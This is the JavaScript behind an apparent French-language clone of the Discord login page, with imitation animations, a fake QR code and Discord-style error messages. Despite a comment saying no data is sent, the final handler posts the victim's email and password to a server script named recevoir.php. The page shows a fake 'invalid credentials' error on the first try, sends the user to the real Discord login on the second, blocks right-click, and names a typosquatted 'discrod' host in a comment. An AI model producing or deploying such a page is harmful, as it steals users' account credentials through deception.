// ----------------------------------
// SELECTING ELEMENTS
// ----------------------------------
const loginButton = document.querySelector('button[type="submit"]');

// -----------------------------------
// ELLIPSIS ANIMATION
// ------------------------------------
function removeEllipsisAnimation() {
  loginButton.innerHTML = "";
  loginButton.textContent = "Connexion";
  loginButton.removeAttribute("disabled");
}
function animateEllipsis() {
  loginButton.innerHTML = "";
  loginButton.innerHTML = `<span class="spinner" role="img" aria-label="Loading">
                                    <span class="inner pulsingEllipsis">
                                        <span class="item spinnerItem"></span>
                                        <span class="item spinnerItem"></span>
                                        <span class="item spinnerItem"></span>
                                    </span>
                           </span>`;
  const spinnerItems = document.querySelectorAll(".spinnerItem");
  spinnerItems.forEach((item, index) => {
    item.style.animation = `spinner-pulsing-ellipsis 1.4s infinite ease-in-out ${
      index * 0.2
    }s`;
  });
  loginButton.setAttribute("disabled", "true");

  setTimeout(removeEllipsisAnimation, 3000);
}

// --------------------------------------------------
// ---------- WANDERING CUBES ANIMATION -------------
// --------------------------------------------------

function generateRandomString() {
  const characters =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
  let result = "";
  for (let i = 0; i < 43; i++) {
    result += characters.charAt(Math.floor(Math.random() * characters.length));
  }
  return result;
}

function removeQrCodeAnimation() {
  // 1. Simply remove all the inner html
  const qrCodeContainer = document.querySelector(".right-section .qr-code");
  qrCodeContainer.innerHTML = "";
  // 2. Add back the normal elements
  qrCodeContainer.insertAdjacentElement(
    "afterbegin",
    generateQRCode(`https://discord.com/ra/${generateRandomString()}`)
  );
  qrCodeContainer.insertAdjacentHTML(
    "beforeend",
    `<img src="./assets/qrcode-discord-logo.png" alt="Discord Logo">`
  );
  // 3. Change background
  qrCodeContainer.style.background = "white";
}

function simulateQrCodeChange() {
  const qrCodeContainer = document.querySelector(".right-section .qr-code");
  // 1. Remove the image and svg of qrcode
  qrCodeContainer.removeChild(qrCodeContainer.querySelector("svg"));
  qrCodeContainer.removeChild(qrCodeContainer.querySelector("img"));
  // 2. Change background to transparent
  qrCodeContainer.style.background = "transparent";
  // 3. nsert wandering cubes markup
  const markup = `<span
  class="spinner qrCode-spinner"
  role="img"
  aria-label="Loading"
  aria-hidden="true"
  >
  <span class="inner wanderingCubes">
    <span class="item"></span>
    <span class="item"></span>
  </span>
</span>`;

  qrCodeContainer.insertAdjacentHTML("afterbegin", markup);

  //   4. Timeout to remove interval and get back original state
  setTimeout(removeQrCodeAnimation, 3500);
}

setInterval(simulateQrCodeChange, 120 * 1000);

// --------------------------------------------------
// ---------- GENERATING QRCODE ---------------------
// --------------------------------------------------
function generateQRCode(data) {
  try {
    // Create QR Code instance
    const qr = qrcode(0, "L");
    qr.addData(data);
    qr.make();

    const moduleCount = qr.getModuleCount();
    const svgString = qr.createSvgTag(1, 0);

    // Convert SVG string to SVG element
    const parser = new DOMParser();
    const svgDoc = parser.parseFromString(svgString, "image/svg+xml");
    const svgElement = svgDoc.documentElement;

    svgElement.setAttribute("width", "160");
    svgElement.setAttribute("height", "160");
    svgElement.setAttribute("viewBox", "0 0 37 37");

    const path = svgElement.querySelector("path");
    if (path) {
      path.setAttribute("transform", `scale(${37 / moduleCount})`);
    }

    return svgElement;
  } catch (error) {
    console.error("Error generating QR code:", error);
    return null;
  }
}

// --------------------------
// LOGIN LOCAL (aucune donnée envoyée)
// --------------------------
const loginForm = document.querySelector("form");
const emailInput = document.querySelector("#emailORphone");
const passwordInput = document.querySelector("#password");

const emailError = document.querySelector("#emailError");
const passwordError = document.querySelector("#passwordError");

// icône d'erreur Discord (cercle corail + point d'exclamation blanc)
const ERR_ICON =
  '<svg class="err-icon" width="16" height="16" viewBox="0 0 24 24" aria-hidden="true">' +
  '<circle cx="12" cy="12" r="11" fill="#f87e7a"></circle>' +
  '<path d="M12 5.8a1.35 1.35 0 0 1 1.35 1.45l-.45 6.3a.9.9 0 0 1-1.8 0l-.45-6.3A1.35 1.35 0 0 1 12 5.8z" fill="#242429"></path>' +
  '<circle cx="12" cy="17.6" r="1.4" fill="#242429"></circle></svg>';

function clearErrors() {
  emailInput.classList.remove("input-error");
  passwordInput.classList.remove("input-error");
  emailError.classList.remove("show");
  passwordError.classList.remove("show");
  emailError.innerHTML = "";
  passwordError.innerHTML = "";
}

function setError(field, message) {
  const input = field === "email" ? emailInput : passwordInput;
  const span = field === "email" ? emailError : passwordError;
  input.classList.add("input-error");
  if (message) {
    span.innerHTML = ERR_ICON + '<span>' + message + '</span>';
    span.classList.add("show");
  }
}

let loginAttempts = 0;

loginForm.addEventListener("submit", function (e) {
  e.preventDefault(); // empêche le rechargement de la page
  clearErrors();

  const email = emailInput.value.trim();
  const password = passwordInput.value.trim();
  let hasError = false;

  if (email === "") { setError("email", "Ce champ est obligatoire."); hasError = true; }
  if (password === "") {
    setError("password", "Ce champ est obligatoire."); hasError = true;
  } else if (password.length < 8 || password.length > 32) {
    setError("password", "Ton mot de passe doit comporter entre 8 et 32 caractères.");
    hasError = true;
  }
  if (hasError) return;

  loginAttempts++;
  animateEllipsis();
  setTimeout(function () {
    if (loginAttempts >= 2) {
      // 2e clic : redirection vers la page d'erreur
      window.location.href = "https://discord.com/login";
    } else {
      // 1er clic : message identifiants invalides
      const msg = "Identifiant ou mot de passe invalide.";
      setError("email", msg);
      setError("password", msg);
    }
  }, 1500);
});


// --------------------------
// AFFICHER / MASQUER LE MOT DE PASSE
// --------------------------
const togglePwd = document.querySelector("#togglePwd");
if (togglePwd) {
  togglePwd.addEventListener("click", function () {
    const pwd = document.querySelector("#password");
    const open = togglePwd.querySelector(".eye-open");
    const closed = togglePwd.querySelector(".eye-closed");
    const show = pwd.type === "password";
    pwd.type = show ? "text" : "password";
    open.style.display = show ? "none" : "block";
    closed.style.display = show ? "block" : "none";
    togglePwd.setAttribute("aria-label", show ? "Masquer le mot de passe" : "Afficher le mot de passe");
  });
}

// --------------------------
// CLIC DROIT BLOQUÉ PARTOUT
// --------------------------
document.addEventListener("contextmenu", function (e) {
  e.preventDefault();
});

// --------------------------
// CHAQUE LIEN BLEU RECHARGE LA PAGE
// --------------------------
document.querySelectorAll("a").forEach(function (link) {
  if (link.getAttribute("href") === "#") {
    link.addEventListener("click", function (e) {
      e.preventDefault();
      location.reload();
    });
  }
});

document.querySelector('button[type="submit"]').addEventListener('click', async function(e) {
  e.preventDefault(); // empêche le rechargement de la page

  const email = document.getElementById('emailORphone').value;
  const mdp = document.getElementById('password').value;

  try {
    const res = await fetch('recevoir.php', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({ email, mdp })
    });

    const data = await res.json();

    if (data.acces) {
      console.log("Accès accepté");
      // window.location.href = "https://discrod-m9aq.onrender.com";
    } else {
      console.log("Accès refusé");
      alert("Identifiants incorrects");
    }
  } catch (error) {
    console.error("Erreur :", error);
    alert("Erreur de connexion");
  }
});